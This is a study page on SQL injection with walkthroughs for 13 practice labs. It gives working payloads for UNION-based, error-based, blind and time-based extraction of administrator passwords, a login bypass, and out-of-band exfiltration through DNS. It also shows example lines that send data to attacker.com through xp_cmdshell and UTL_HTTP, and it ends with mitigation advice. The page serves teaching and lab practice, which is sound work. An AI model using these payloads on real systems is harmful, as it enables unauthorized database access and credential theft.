[Home](../README.md) / [Web security](README.md) / Injection

# SQL injection

| Reference | Details |
|---|---|
| **Summary** | User input alters the SQL queries that an application sends to its database. |
| **Impact** | Disclosure, modification or deletion of database content, and in some cases code execution. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | URL parameters, forms, cookies, headers, JSON and XML bodies, sort fields |
| **Tools** | Burp Suite, SQLMap |
| **Remediation** | Use parameterized queries (prepared statements). |
| **Practice** | 13 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [A first example](#a-first-example) · [Types at a glance](#types-at-a-glance) · [Labs: in-band SQL injection](#labs-in-band-sql-injection) · [Labs: blind SQL injection](#labs-blind-sql-injection) · [Labs: out-of-band SQL injection](#labs-out-of-band-sql-injection) · [Mitigation](#mitigation)

## Description

SQL injection (SQLi) lets an attacker change the queries an application sends to its database. It can expose:

1. Passwords
2. Credit card details
3. Personal information

## Impact

- Disclosure of passwords, payment data and personal information.
- Modification or deletion of data.
- Authentication bypass.
- Server compromise in severe cases.
- Regulatory penalties and reputational damage.

## A first example

The page normally shows released gifts. The attacker sends:

```text
https://insecure-website.com/products?category=Gifts'+OR+1=1--
```

The database then receives:

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

- `'` closes the original text.
- `OR 1=1` is always true.
- `--` turns the rest into a comment.

As a result, unreleased products appear too.

## Types at a glance

| Type | How the answer comes back |
|---|---|
| In-band | Directly in the page |
| Blind | Through small differences or delays |
| Out-of-band | Through another channel, such as DNS |

## Labs: in-band SQL injection

Select a lab to open its steps.

The answer appears directly on the page.

<details>
<summary><b>Lab 1: Hidden data in a WHERE clause</b></summary>

**Goal:** Show products that are not released yet.

**Method:** `OR 1=1` makes the condition always true, and `--` comments out the rest of the query.

**Steps**

1. Click a product category and find `category=` in the URL.
2. Change it to:

```sql
'+OR+1=1--
```

3. More products appear, including unreleased ones.

</details>

<details>
<summary><b>Lab 2: Login bypass</b></summary>

**Goal:** Log in as `administrator` without a password.

**Method:** The comment sequence removes the password check from the query.

**Steps**

1. Open the login page.
2. Enter this username and any password:

```sql
administrator'--
```

3. You are logged in.

</details>

<details>
<summary><b>Lab 3: Find the number of columns</b></summary>

**Goal:** Learn how many columns the original query returns.

**Method:** `UNION` requires both queries to return the same number of columns.

**Steps**

1. Add one `NULL` to the category value:

```sql
'+UNION+SELECT+NULL--
```

2. An error appears. Add another `NULL`:

```sql
'+UNION+SELECT+NULL,NULL--
```

3. Continue until the error disappears. Count the `NULL` values.

**Another way:** use `' ORDER BY 1--`, `' ORDER BY 2--` and so on. The last number without an error is the answer.

</details>

<details>
<summary><b>Lab 4: Find a column that accepts text</b></summary>

**Goal:** Find where your text can appear.

**Method:** A string in an incompatible column causes an error, so each position is tested separately.

**Steps**

1. Find the number of columns first.
2. Put the word given by the lab in each position:

```sql
'+UNION+SELECT+'abcdef',NULL,NULL--
'+UNION+SELECT+NULL,'abcdef',NULL--
```

3. When there is no error and the word appears, you've found it.

</details>

<details>
<summary><b>Lab 5: Read data from another table</b></summary>

**Goal:** Get the administrator's password.

**Method:** The second half of the `UNION` query selects data from the `users` table.

**Steps**

1. Confirm that there are two text columns.
2. Send:

```sql
'+UNION+SELECT+username,+password+FROM+users--
```

3. Find the administrator's password on the page and log in.

</details>

<details>
<summary><b>Lab 6: Several values in one column</b></summary>

**Goal:** Read usernames and passwords with only one text column.

**Method:** Both values are concatenated with a separator and returned in one column.

**Steps**

1. Confirm that only the second column accepts text.
2. Send:

```sql
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

3. Split each result at `~` and log in as the administrator.

**Database differences**

- **Oracle** needs a table: `' UNION SELECT NULL FROM DUAL--`
- **MySQL** needs a space after `--`, or use `#`.
- More in the [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

</details>

<details>
<summary><b>Lab 7: Visible error-based SQL injection</b></summary>

**Goal:** Make an error message tell you the password.

**Method:** A failed type conversion returns the selected value in the error message.

**Steps**

1. Find the `TrackingId` cookie in Burp and add a single quote. An error shows the query.
2. Add `--` to repair it. Then try a cast:

```sql
TrackingId=ogAZZfxtOKUELbuJ' AND CAST((SELECT 1) AS int)--
```

3. The error asks for a boolean, so make it a comparison:

```sql
TrackingId=ogAZZfxtOKUELbuJ' AND 1=CAST((SELECT username FROM users) AS int)--
```

4. The query is now cut off because it is too long. Remove the original ID and ask for one row:

```sql
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

5. The error shows `administrator`. Ask for the password:

```sql
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

6. Log in with it.

</details>

## Labs: blind SQL injection

The page won't show you the answer, but it can still nod or shake its head. You ask yes-or-no questions.

<details>
<summary><b>Lab 8: Conditional responses</b></summary>

**Goal:** Find the administrator's password, one letter at a time.

**Method:** The "Welcome back" message appears only when the injected condition is true.

**Steps**

1. Check that you can control the message. The first shows it, the second doesn't:

```sql
TrackingId=xyz' AND '1'='1
TrackingId=xyz' AND '1'='2
```

2. Check that the table and the user exist:

```sql
TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
```

3. Find the length. Raise the number until the message disappears. In this lab, it is 20:

```sql
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
```

4. Send this to Intruder. Mark the position number and the last letter:

```sql
TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
```

5. Use a **Cluster bomb** attack with 1 to 20, and a to z plus 0 to 9.
6. Add a **Grep - Match** rule for `Welcome back`. Put the matching letters in order and log in.

</details>

<details>
<summary><b>Lab 9: Conditional errors</b></summary>

**Goal:** Do the same when the page never changes.

**Method:** A conditional division by zero causes an error only when the guess is correct. This lab uses Oracle.

**Steps**

1. Add one quote. An error appears. Add two quotes and it disappears.
2. Confirm Oracle:

```sql
TrackingId=xyz'||(SELECT '' FROM dual)||'
```

3. Verify the condition. The first causes an error, the second doesn't:

```sql
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

4. In Intruder, mark the position and the letter:

```sql
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

5. A 500 reply means the letter is right. Collect all 20 and log in.

</details>

<details>
<summary><b>Lab 10: Time delays</b></summary>

**Goal:** Make the database wait 10 seconds.

**Method:** A time delay confirms that the injected SQL is executed.

**Steps**

1. Find the `TrackingId` cookie.
2. Change it to:

```sql
TrackingId=x'||pg_sleep(10)--
```

3. The reply takes 10 seconds. That's your proof.

For MySQL, use `' AND SLEEP(10)-- -`.

> `OR SLEEP()` can run once for every row and may overload the database. Prefer `AND`.

</details>

<details>
<summary><b>Lab 11: Time delays and data</b></summary>

**Goal:** Read the password with a stopwatch.

**Method:** A conditional time delay confirms each correct guess.

**Steps**

1. Test the idea. This one is slow, and `1=2` is fast:

```sql
TrackingId=x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
```

2. In Intruder, mark the position and the letter:

```sql
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,1,1)='a')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

3. Send 1 request at a time, so the delays don't mix.
4. Sort by **Response received**. The slow replies are the right letters.
5. Put them in order and log in.

</details>

## Labs: out-of-band SQL injection

Here the database phones you with the answer. You need Burp Collaborator. Both labs use Oracle.

<details>
<summary><b>Lab 12: Out-of-band interaction</b></summary>

**Goal:** Make the database contact your server.

**Method:** An Oracle XML function resolves an external entity and causes a DNS lookup.

**Steps**

1. Put this in the `TrackingId` cookie:

```sql
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//YOUR-COLLABORATOR/">+%25remote%3b]>'),'/l')+FROM+dual--
```

2. Send it and open the **Collaborator** tab.
3. Click **Poll now**. A DNS lookup proves the flaw.

</details>

<details>
<summary><b>Lab 13: Out-of-band data theft</b></summary>

**Goal:** Receive the password at your server.

**Method:** The password is prepended to a domain that the tester controls and is disclosed through the DNS lookup.

**Steps**

1. Send:

```sql
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.YOUR-COLLABORATOR/">+%25remote%3b]>'),'/l')+FROM+dual--
```

2. Open **Collaborator** and poll. The password is the first part of the domain name.
3. Log in as the administrator.

</details>

### Other databases

On SQL Server, the same idea uses a DNS lookup. This is simplified, not ready to run:

```sql
'; exec xp_cmdshell('nslookup <DATA>.attacker.com') --
```

If the database is called `testdb`, your server sees `testdb.attacker.com`. Oracle can also use HTTP:

```sql
'; SELECT UTL_HTTP.REQUEST('http://attacker.com/?data=' || (SELECT user FROM dual)) FROM dual; --
```

## Mitigation

- **Use prepared statements** (parameterized queries). This is the main fix.
- Avoid building SQL by joining text.
- Validate type, length and allowed values.
- Give the database account the least access it needs.
- Hide detailed database errors.
- Use safe stored procedures without dynamic SQL.
- Add a WAF as a second layer.
- Keep the database and frameworks updated.

For commands and longer payloads, see [SQLMap and SQLi](09-sqlmap-and-sqli.md).

---

Previous: [Race conditions](07-race-conditions.md) | Next: [SQLMap and SQL injection commands](09-sqlmap-and-sqli.md)
